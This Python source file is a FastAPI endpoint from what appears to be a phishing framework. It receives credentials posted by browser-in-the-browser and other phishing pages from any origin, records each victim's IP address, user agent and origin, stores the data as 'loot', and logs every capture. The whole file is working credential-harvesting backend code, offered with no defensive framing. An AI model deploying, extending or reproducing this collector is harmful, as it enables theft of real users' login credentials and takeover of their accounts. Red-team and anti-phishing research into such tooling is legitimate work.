"""Public credential collection endpoint for BitB and other delivery payloads."""

from __future__ import annotations

import json
import logging

from fastapi import APIRouter, Request
from fastapi.responses import JSONResponse

from server.models import AsyncSessionLocal
from server.models.loot import Loot

logger = logging.getLogger(__name__)

router = APIRouter(tags=["collect"])


@router.options("/collect")
async def collect_preflight():
    return JSONResponse(
        content="",
        headers={
            "Access-Control-Allow-Origin": "*",
            "Access-Control-Allow-Methods": "POST, OPTIONS",
            "Access-Control-Allow-Headers": "Content-Type",
            "Access-Control-Max-Age": "86400",
        },
    )


@router.post("/collect")
async def collect_credentials(request: Request):
    try:
        data = await request.json()
    except Exception:
        body = await request.body()
        try:
            data = json.loads(body)
        except Exception:
            data = {"raw": body.decode(errors="replace")}

    ip = request.client.host if request.client else "unknown"
    ua = request.headers.get("user-agent", "unknown")
    origin = request.headers.get("origin", "unknown")

    loot_data = dict(data)
    loot_data["ip"] = ip
    loot_data["user_agent"] = ua
    loot_data["origin"] = origin

    source = data.get("_source", "phishing")
    email = data.get("email", data.get("username", data.get("loginfmt", "")))

    async with AsyncSessionLocal() as db:
        loot = Loot(
            session_id=None,
            category="credential",
            source=source,
            data=loot_data,
        )
        db.add(loot)
        await db.commit()

    logger.info("Captured credential from %s (%s)", ip, email or "?")

    return JSONResponse(
        content={"status": "ok"},
        headers={"Access-Control-Allow-Origin": "*"},
    )
